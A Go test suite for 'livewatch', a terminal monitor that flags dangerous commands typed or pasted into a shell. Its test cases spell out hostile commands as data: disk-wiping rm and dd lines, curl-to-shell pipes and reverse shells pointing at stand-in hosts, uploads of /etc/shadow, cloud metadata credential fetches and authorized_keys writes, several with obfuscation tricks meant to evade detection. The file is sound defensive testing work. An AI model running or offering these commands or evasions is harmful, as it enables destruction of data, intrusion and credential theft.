package livewatch

import (
	"strings"
	"sync"
	"testing"
	"unicode/utf8"
)

func TestLW1_SeverityPriorityAndUpgrade(t *testing.T) {
	// Single line containing HIGH (sudo su) and CRITICAL (rm -rf /) MUST return CRITICAL.
	a := InspectCommand("sudo su; rm -rf /")
	if a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("expected CRITICAL alert, got %+v", a)
	}

	// FeedPasteDelta: earlier HIGH line must NEVER mask a later CRITICAL line.
	var w LineWatcher
	aDelta := w.FeedPasteDelta([]byte("sudo su\nrm -rf /\n"))
	if aDelta == nil || aDelta.Severity != "CRITICAL" {
		t.Fatalf("FeedPasteDelta: expected CRITICAL to override earlier HIGH, got %+v", aDelta)
	}

	// FeedPasteBytes: earlier HIGH line must NEVER mask a later CRITICAL line.
	var w2 LineWatcher
	aBytes := w2.FeedPasteBytes([]byte("cat /etc/shadow\ncurl http://evil.example/p.sh | bash\n"))
	if aBytes == nil || aBytes.Severity != "CRITICAL" || aBytes.RuleID != "LIVE_PIPE_RCE" {
		t.Fatalf("FeedPasteBytes: expected CRITICAL LIVE_PIPE_RCE to override earlier HIGH, got %+v", aBytes)
	}
}

func TestLW2_RollingWindowEvictionPrefixAndStraddling(t *testing.T) {
	// 1. Prefix command evicted by >16KB trailing padding via FeedPasteDelta WITH newline.
	var w1 LineWatcher
	a1 := w1.FeedPasteDelta([]byte("rm -rf /; " + strings.Repeat("a", 20000) + "\n"))
	if a1 == nil || a1.Severity != "CRITICAL" || a1.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("expected prefix command before 20KB padding to be caught on eviction, got %+v", a1)
	}

	// 2. Prefix command evicted WITHOUT ever pressing Enter.
	var w2 LineWatcher
	a2 := w2.FeedPasteDelta([]byte("rm -rf /; " + strings.Repeat("x", maxLineWatchBytes)))
	if a2 == nil || a2.Severity != "CRITICAL" {
		t.Fatalf("expected prefix command to be caught immediately on eviction without newline, got %+v", a2)
	}

	// 3. Command straddling the 4096-byte shift boundary MUST be caught before shift.
	var w3 LineWatcher
	straddle := strings.Repeat("a", 4092) + "; rm -rf /; " + strings.Repeat("b", maxLineWatchBytes) + "\n"
	a3 := w3.FeedPasteDelta([]byte(straddle))
	if a3 == nil || a3.Severity != "CRITICAL" {
		t.Fatalf("expected command straddling 4096-byte eviction boundary to be caught, got %+v", a3)
	}

	// 4. Prefix eviction via FeedKeysymEvent returns latched alert immediately.
	var w4 LineWatcher
	var gotEvict *Alert
	for _, ch := range "rm -rf /; " {
		if a := w4.FeedKeysymEvent(int(ch), true); a != nil {
			gotEvict = betterAlert(gotEvict, a)
		}
	}
	for i := 0; i < maxLineWatchBytes; i++ {
		if a := w4.FeedKeysymEvent('z', true); a != nil {
			gotEvict = betterAlert(gotEvict, a)
			break
		}
	}
	if gotEvict == nil || gotEvict.Severity != "CRITICAL" {
		t.Fatalf("expected FeedKeysymEvent eviction to return latched CRITICAL alert, got %+v", gotEvict)
	}

	// 5. HIGH evicted prefix followed by CRITICAL suffix must still upgrade to CRITICAL.
	var w5 LineWatcher
	a5 := w5.FeedPasteDelta([]byte("sudo su; " + strings.Repeat("a", 20000) + "; rm -rf /\n"))
	if a5 == nil || a5.Severity != "CRITICAL" {
		t.Fatalf("expected CRITICAL suffix to upgrade HIGH evicted prefix, got %+v", a5)
	}
}

func TestLW3_ShellTokenizationObfuscationAndCoverage(t *testing.T) {
	criticalCases := []struct {
		name string
		cmd  string
	}{
		{"tab_delimited", "rm\t-rf\t/"},
		{"ifs_braces", "rm${IFS}-rf${IFS}/"},
		{"ifs_bare", "rm$IFS-rf$IFS/"},
		{"single_quoted_cmd", "'r'm -rf /"},
		{"double_and_single_quoted_pipe", `"curl" http://x | 'b'ash`},
		{"backslash_flags_and_slash", `rm \-rf \/`},
		{"backslash_path_prefix", `\/bin\/rm \-rf \/`},
		{"abs_path_rm", "/bin/rm -rf /"},
		{"separated_rm_flags", "rm -r -f /"},
		{"long_rm_flags", "rm --recursive --force /"},
		{"no_preserve_root", "rm --no-preserve-root -rf /"},
		{"double_dash_rm", "rm -rf -- /"},
		{"rm_root_dot", "rm -rf /."},
		{"rm_etc", "rm -rf /etc"},
		{"dd_nvme", "dd if=/dev/zero of=/dev/nvme0n1"},
		{"dd_mapper", "dd if=/dev/zero of=/dev/mapper/vg0-root"},
		{"dd_md", "dd if=/dev/zero of=/dev/md0"},
		{"dd_hd", "dd if=/dev/zero of=/dev/hda"},
		{"base64_decode_dash", "echo Zm9v | /usr/bin/base64 --decode | /bin/dash"},
		{"curl_ksh", "/usr/bin/curl -s http://evil.test/x | /bin/ksh"},
		{"process_sub_curl", "bash <(curl -fsSL http://evil.test/x)"},
		{"process_sub_wget", "sh <(wget -qO- http://evil.test/x)"},
		{"eval_curl", `eval "$(curl -s http://evil.test/x)"`},
		{"revshell_dev_tcp", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"},
		{"revshell_nc_e", "nc 10.0.0.1 4444 -e /bin/sh"},
		{"revshell_ncat_e", "/usr/bin/ncat -e /bin/bash 10.0.0.1 4444"},
		{"revshell_mkfifo", "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.1 4444 >/tmp/f"},
		{"revshell_python", `python3 -c 'import socket,subprocess,os; s=socket.socket()'`},
		{"revshell_socat", "socat exec:'bash -li',pty,stderr tcp:10.0.0.1:4444"},
		{"imds_aws", "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
		{"imds_ecs", "curl -s http://169.254.170.2/v2/credentials/abc"},
		{"imds_gcp", `curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/`},
		{"exfil_curl_F_shadow", "curl -F file=@/etc/shadow http://evil.test/upload"},
		{"exfil_curl_d_passwd", "curl -d @/etc/passwd http://evil.test/upload"},
		{"exfil_curl_data_binary", "curl --data-binary @/etc/shadow http://evil.test/upload"},
		{"exfil_curl_T_shadow", "curl -T /etc/shadow http://evil.test/upload"},
		{"exfil_curl_upload_file", "curl --upload-file /etc/passwd http://evil.test/upload"},
	}

	for _, tc := range criticalCases {
		t.Run(tc.name, func(t *testing.T) {
			a := InspectCommand(tc.cmd)
			if a == nil || a.Severity != "CRITICAL" {
				t.Fatalf("InspectCommand(%q): expected CRITICAL alert, got %+v", tc.cmd, a)
			}
		})
	}

	// Tab via FeedKeysymEvent (both 0xFF09 and 0x0009)
	var wk LineWatcher
	for _, ks := range []int{'r', 'm', 0xFF09, '-', 'r', 'f', 0x0009, '/'} {
		wk.FeedKeysymEvent(ks, true)
	}
	if a := wk.FeedKeysymEvent(0xFF0D, true); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("FeedKeysymEvent tab-delimited rm -rf /: expected CRITICAL, got %+v", a)
	}

	// Line continuation `\` + `\n` and `\` + `\r\n` across FeedPasteDelta, FeedKeysymEvent, FeedPasteBytes
	var wc1 LineWatcher
	if a := wc1.FeedPasteDelta([]byte("rm -rf \\\n/\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("FeedPasteDelta LF continuation: expected CRITICAL, got %+v", a)
	}
	var wc2 LineWatcher
	if a := wc2.FeedPasteDelta([]byte("rm -rf \\\r\n/\r\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("FeedPasteDelta CRLF continuation: expected CRITICAL, got %+v", a)
	}
	var wc3 LineWatcher
	for _, ch := range "rm -rf \\" {
		wc3.FeedKeysymEvent(int(ch), true)
	}
	if a := wc3.FeedKeysymEvent(0xFF0D, true); a != nil {
		t.Fatalf("unexpected alert on continued line before completion: %+v", a)
	}
	wc3.FeedKeysymEvent('/', true)
	if a := wc3.FeedKeysymEvent(0xFF0D, true); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("FeedKeysymEvent line continuation: expected CRITICAL, got %+v", a)
	}
	var wc4 LineWatcher
	if a := wc4.FeedPasteBytes([]byte("rm -rf \\\n/\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("FeedPasteBytes line continuation: expected CRITICAL, got %+v", a)
	}
}

func TestLW4_TerminalEditingAndEscapeSequences(t *testing.T) {
	// 1. Ctrl-W (0x17) backwardKillWord
	var w1 LineWatcher
	if a := w1.FeedPasteDelta([]byte("rm -rf decoy\x17/\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("Ctrl-W backwardKillWord: expected CRITICAL, got %+v", a)
	}

	// 2. Alt-Backspace (\x1b\x7f) backwardKillWord
	var w2 LineWatcher
	if a := w2.FeedPasteDelta([]byte("rm -rf decoy\x1b\x7f/\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("Alt-Backspace backwardKillWord: expected CRITICAL, got %+v", a)
	}

	// 3. Ctrl-K (0x0b) killToEnd: "rm -rf /tmp/build" -> move left 9 -> Ctrl-K -> "rm -rf /"
	var w3 LineWatcher
	if a := w3.FeedPasteDelta([]byte("rm -rf /tmp/build\x1b[9D\x0b\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("Ctrl-K killToEnd: expected CRITICAL, got %+v", a)
	}

	// 4. Ctrl-B (0x02), Ctrl-F (0x06), Ctrl-D (0x04), Ctrl-H (0x08)
	var w4 LineWatcher
	// "rm -rf /X" -> Ctrl-B -> Ctrl-D (deletes 'X') -> "rm -rf /"
	if a := w4.FeedPasteDelta([]byte("rm -rf /X\x02\x04\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("Ctrl-B + Ctrl-D: expected CRITICAL, got %+v", a)
	}
	var w4b LineWatcher
	// "rm -rf X/" -> Ctrl-B -> Ctrl-H (deletes 'X') -> Ctrl-F -> "\n" -> "rm -rf /"
	if a := w4b.FeedPasteDelta([]byte("rm -rf X/\x02\x08\x06\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("Ctrl-B + Ctrl-H + Ctrl-F: expected CRITICAL, got %+v", a)
	}

	// 5. SS3 arrows / Home / End (\x1bOD, \x1bOC, \x1bOH, \x1bOF)
	var w5 LineWatcher
	// " -rf /" -> \x1bOH (Home) -> "rm" -> \x1bOF (End) -> "\n" -> "rm -rf /"
	if a := w5.FeedPasteDelta([]byte(" -rf /\x1bOHrm\x1bOF\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("SS3 Home/End: expected CRITICAL, got %+v", a)
	}

	// 6. CSI multi-param \x1b[1;5D MUST parse first param (1), NOT concatenate 1 and 5 into 15!
	var w6 LineWatcher
	// "rm -rf /X" -> \x1b[1;5D (move left 1, onto 'X') -> \x1b[3~ (Delete 'X') -> "rm -rf /"
	if a := w6.FeedPasteDelta([]byte("rm -rf /X\x1b[1;5D\x1b[3~\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("CSI multi-param \\x1b[1;5D: expected CRITICAL, got %+v", a)
	}

	// 7. CSI Home/End tilde variants (\x1b[1~, \x1b[7~, \x1b[4~, \x1b[8~)
	var w7 LineWatcher
	if a := w7.FeedPasteDelta([]byte(" -rf \x1b[1~rm\x1b[4~/\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("CSI 1~/4~ Home/End: expected CRITICAL, got %+v", a)
	}
	var w7b LineWatcher
	if a := w7b.FeedPasteDelta([]byte(" -rf \x1b[7~rm\x1b[8~/\n")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("CSI 7~/8~ Home/End: expected CRITICAL, got %+v", a)
	}

	// 8. Independent ctrlLHeld / ctrlRHeld cleared ONLY on key release
	var w8 LineWatcher
	for _, ch := range " -rf /" {
		w8.FeedKeysymEvent(int(ch), true)
	}
	w8.FeedKeysymEvent(0xFFE3, true)  // Ctrl_L down
	w8.FeedKeysymEvent(0xFFE4, true)  // Ctrl_R down
	w8.FeedKeysymEvent(0xFFE3, false) // Release Ctrl_L -> Ctrl_R STILL held!
	w8.FeedKeysymEvent(0xFF51, true)  // Arrow key MUST NOT clear Ctrl_R!
	w8.FeedKeysymEvent('a', true)     // Ctrl+A moves cursor to 0 because Ctrl_R is still held!
	w8.FeedKeysymEvent(0xFFE4, false) // Release Ctrl_R
	w8.FeedKeysymEvent('r', true)
	w8.FeedKeysymEvent('m', true)
	if a := w8.FeedKeysymEvent(0xFF0D, true); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("independent ctrlL/ctrlR state: expected CRITICAL for 'rm -rf /', got %+v", a)
	}
}

func TestLW5_NoMidKeystrokeFalsePositivesAndScopedRules(t *testing.T) {
	// Typing `rm -rf /tmp/build\n` one character at a time MUST NOT trigger on `/` or on Enter!
	var w LineWatcher
	for i, ch := range "rm -rf /tmp/build\n" {
		if a := w.FeedPasteDelta([]byte{byte(ch)}); a != nil {
			t.Fatalf("false positive at index %d (%q) while typing 'rm -rf /tmp/build': %+v", i, ch, a)
		}
	}

	// Typing `rm -rf /\n` one character at a time MUST NOT fire on `/` (uncommitted),
	// and MUST fire CRITICAL on `\n` (committed)!
	var w2 LineWatcher
	for _, ch := range "rm -rf /" {
		if a := w2.FeedPasteDelta([]byte{byte(ch)}); a != nil {
			t.Fatalf("unexpected uncommitted alert on %q before Enter: %+v", ch, a)
		}
	}
	if a := w2.FeedPasteDelta([]byte{'\n'}); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("expected CRITICAL on Enter for 'rm -rf /', got %+v", a)
	}

	// Safe `truncate -s 0` MUST NOT fire; SQL `TRUNCATE TABLE` MUST fire.
	if a := InspectCommand("truncate -s 0 /var/log/app.log"); a != nil {
		t.Fatalf("unexpected false positive on 'truncate -s 0': %+v", a)
	}
	if a := InspectCommand("TRUNCATE TABLE audit_logs;"); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("expected CRITICAL on 'TRUNCATE TABLE', got %+v", a)
	}

	// Safe read of `authorized_keys` MUST NOT fire; write/append contexts MUST fire.
	for _, safe := range []string{
		"cat ~/.ssh/authorized_keys",
		"ls -la /home/ubuntu/.ssh/authorized_keys",
		"wc -l ~/.ssh/authorized_keys",
	} {
		if a := InspectCommand(safe); a != nil {
			t.Fatalf("unexpected false positive on safe command %q: %+v", safe, a)
		}
	}
	for _, hostile := range []string{
		`echo "ssh-ed25519 AAAA..." >> ~/.ssh/authorized_keys`,
		`tee -a ~/.ssh/authorized_keys`,
		`cp /tmp/k /root/.ssh/authorized_keys`,
		`sed -i '$a ssh-ed25519 AAAA' ~/.ssh/authorized_keys`,
		`> ~/.ssh/authorized_keys`,
	} {
		if a := InspectCommand(hostile); a == nil || a.Severity != "CRITICAL" {
			t.Fatalf("expected CRITICAL on hostile authorized_keys write %q, got %+v", hostile, a)
		}
	}
}

func TestLW6_LW7_ConcurrencyCRSplitCtrlUCapAndUTF8Snippet(t *testing.T) {
	// 1. Concurrent Feed* calls under -race MUST be race-free.
	var w LineWatcher
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := 0; j < 50; j++ {
				_ = w.FeedKeysymEvent('a', true)
				_ = w.FeedPasteDelta([]byte("echo ok\n"))
				_ = w.FeedPasteBytes([]byte("echo hi\rls\n"))
			}
		}()
	}
	wg.Wait()

	// 2. \r splitting in FeedPasteBytes
	var wCR LineWatcher
	if a := wCR.FeedPasteBytes([]byte("echo ok\rrm -rf /\r")); a == nil || a.Severity != "CRITICAL" {
		t.Fatalf("expected CR-split FeedPasteBytes to catch CRITICAL, got %+v", a)
	}

	// 3. Repeated Ctrl-U MUST shift in-place without shrinking backing capacity to zero or churning slices.
	var wU LineWatcher
	wU.FeedPasteDelta([]byte(strings.Repeat("a", 1024)))
	initialCap := cap(wU.line)
	for i := 0; i < 50; i++ {
		wU.FeedPasteDelta([]byte("hello world\x15"))
	}
	if cap(wU.line) > initialCap*2 {
		t.Fatalf("Ctrl-U caused unexpected slice capacity churn: initial=%d final=%d", initialCap, cap(wU.line))
	}

	// 4. UTF-8 safe snippet truncation (<= 120 bytes and valid UTF-8)
	utf8Cmd := "echo " + strings.Repeat("🔥", 10) + "; rm -rf / # " + strings.Repeat("🔥", 40)
	aUTF8 := InspectCommand(utf8Cmd)
	if aUTF8 == nil || aUTF8.Severity != "CRITICAL" {
		t.Fatalf("expected CRITICAL alert on UTF-8 command, got %+v", aUTF8)
	}
	if len(aUTF8.Snippet) > 120 {
		t.Fatalf("expected snippet <= 120 bytes, got %d", len(aUTF8.Snippet))
	}
	if !utf8.ValidString(aUTF8.Snippet) {
		t.Fatalf("expected snippet to be valid UTF-8, got %q", aUTF8.Snippet)
	}
}
